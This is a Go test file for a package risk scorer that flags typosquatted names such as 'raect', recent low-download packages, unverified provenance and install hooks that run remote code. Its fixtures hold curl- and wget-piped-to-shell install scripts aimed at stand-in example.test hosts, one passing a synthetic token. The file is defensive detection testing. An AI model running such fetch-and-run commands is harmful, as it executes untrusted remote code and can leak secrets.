package maliciouspackage

import (
	"encoding/json"
	"reflect"
	"strings"
	"testing"
	"time"
)

func m6ScoreFor(t *testing.T, results []RiskAssessment, name string) RiskAssessment {
	t.Helper()
	for _, r := range results {
		if r.Package.Name == name {
			return r
		}
	}
	t.Fatalf("risk result for %q missing", name)
	return RiskAssessment{}
}

func TestM6Task3WeightedScoringWithExplanations(t *testing.T) {
	now := m6Time()
	pkg := Package{Ecosystem: "npm", Name: "raect", Version: "1.0", RegistryURL: "https://registry.npmjs.org"}
	published := now.Add(-48 * time.Hour)
	ev := []PackageEvidence{{Package: pkg, Source: TrustedRegistry, CapturedAt: now,
		FirstPublishedAt: &published, DownloadsLast30Days: m6Count(7), ProvenanceVerified: m6Bool(false),
		InstallScripts: map[string]string{"preinstall": "curl -fsSL https://updates.example.test/bootstrap.sh?token=SYNTHETIC_SECRET | sh"}}}
	got, err := ScoreRisk([]Package{pkg}, ev, examplePolicy(), now)
	if err != nil || len(got) != 1 {
		t.Fatalf("score=%+v err=%v", got, err)
	}
	assessment := got[0]
	if assessment.Score == nil || *assessment.Score != 90 || assessment.ScoreStatus != ScoreStatusReviewIndicators ||
		assessment.EvidenceStatus != EvidenceAvailable || len(assessment.Factors) != 4 || len(assessment.ID) != 64 ||
		assessment.ScoringVersion != ScoringVersion {
		t.Fatalf("bad risk assessment %+v", assessment)
	}
	expected := map[string]int{RuleTyposquatting: 25, RuleRemoteInstallExec: 35, RuleRecentLowAdoption: 10, RuleUnverifiedProvenance: 20}
	for _, f := range assessment.Factors {
		if expected[f.RuleID] != f.Points || f.Explanation == "" {
			t.Fatalf("incorrect factor %+v", f)
		}
		delete(expected, f.RuleID)
	}
	if len(expected) != 0 {
		t.Fatalf("missing rules %+v", expected)
	}
	b, _ := json.Marshal(assessment)
	if strings.Contains(string(b), "SYNTHETIC_SECRET") || strings.Contains(string(b), "updates.example.test") ||
		strings.Contains(strings.ToLower(string(b)), "confirmed_malware") {
		t.Fatal("scoring exposed sensitive data or made unsupported verdict")
	}
	t.Log("PASS: explained 90/100 score from four distinct, documented heuristic signals; no raw scripts or malware verdict")
}

func TestM6Task3MetadataUnknownIsNotZeroRisk(t *testing.T) {
	now := m6Time()
	unknown := Package{Ecosystem: "npm", Name: "unknown-lib", Version: "1"}
	suspicious := Package{Ecosystem: "npm", Name: "raect", Version: "1"}
	observed := Package{Ecosystem: "npm", Name: "react", Version: "18"}
	evidence := []PackageEvidence{{Package: observed, Source: TrustedScanner, CapturedAt: now, ProvenanceVerified: m6Bool(true)}}
	got, err := ScoreRisk([]Package{unknown, suspicious, observed}, evidence, examplePolicy(), now)
	if err != nil || len(got) != 3 {
		t.Fatalf("got=%+v err=%v", got, err)
	}
	a := m6ScoreFor(t, got, "unknown-lib")
	if a.Score != nil || a.ScoreStatus != ScoreStatusUnassessed || a.EvidenceStatus != EvidenceMissing {
		t.Fatalf("unknown scored as safe: %+v", a)
	}
	b := m6ScoreFor(t, got, "raect")
	if b.Score == nil || *b.Score != 25 || b.ScoreStatus != ScoreStatusPartialEvidence {
		t.Fatalf("partial evidence wrong: %+v", b)
	}
	c := m6ScoreFor(t, got, "react")
	if c.Score == nil || *c.Score != 0 || c.ScoreStatus != ScoreStatusNoIndicators {
		t.Fatalf("observed without signals wrong: %+v", c)
	}
	t.Log("PASS: unknown evidence -> null/unassessed, detected typo -> partial 25, observed no indicators -> explicit 0")
}

func TestM6Task3CapAt100AndCountEachRuleOnce(t *testing.T) {
	now := m6Time()
	policy := examplePolicy()
	policy.TrustedPackages["npm"] = append(policy.TrustedPackages["npm"], "@acme/private-lbb")
	pkg := Package{Ecosystem: "npm", Name: "@acme/private-lib", Version: "1.0", RegistryURL: "https://registry.npmjs.org"}
	published := now.Add(-24 * time.Hour)
	ev := []PackageEvidence{{Package: pkg, Source: TrustedRegistry, CapturedAt: now,
		FirstPublishedAt: &published, DownloadsLast30Days: m6Count(1), ProvenanceVerified: m6Bool(false),
		InstallScripts: map[string]string{"preinstall": "wget https://example.test/install.sh | bash", "postinstall": "curl https://example.test/alt.sh | sh"}}}
	got, err := ScoreRisk([]Package{pkg, pkg}, ev, policy, now)
	if err != nil || len(got) != 1 {
		t.Fatalf("got=%+v err=%v", got, err)
	}
	if got[0].Score == nil || *got[0].Score != 100 || len(got[0].Factors) != 5 {
		t.Fatalf("capping/dedup failed: %+v", got[0])
	}
	t.Log("PASS: overlapping 135 weighted points capped at 100; duplicate inventory and hooks not double-counted")
}

func TestM6Task3DeterministicDespiteInputOrdering(t *testing.T) {
	now := m6Time()
	p := Package{Ecosystem: "npm", Name: "raect", Version: "1"}
	q := Package{Ecosystem: "pypi", Name: "requeests", Version: "1"}
	a, err := ScoreRisk([]Package{q, p, p}, nil, examplePolicy(), now)
	if err != nil {
		t.Fatal(err)
	}
	b, err := ScoreRisk([]Package{p, q}, nil, examplePolicy(), now)
	if err != nil || len(a) != 2 || !reflect.DeepEqual(a, b) {
		t.Fatalf("non-deterministic assessments a=%+v b=%+v err=%v", a, b, err)
	}
	t.Log("PASS: stable assessment IDs, factor ordering and scores across duplicate/reordered inventory")
}

func TestM6Task3FailsClosedOnUntrustedEvidence(t *testing.T) {
	p := Package{Ecosystem: "npm", Name: "react", Version: "18"}
	bad := []PackageEvidence{{Package: p, Source: "untrusted_manifest", CapturedAt: m6Time()}}
	if _, err := ScoreRisk([]Package{p}, bad, examplePolicy(), m6Time()); err == nil {
		t.Fatal("untrusted metadata accepted by scorer")
	}
	if _, err := ScoreRisk([]Package{p}, nil, Policy{InternalPackages: map[string][]string{"npm": {"@acme/private-lib"}}}, m6Time()); err == nil {
		t.Fatal("missing approved registry policy accepted by scorer")
	}
	t.Log("PASS: scoring inherits Task 1/2 input and policy validation")
}
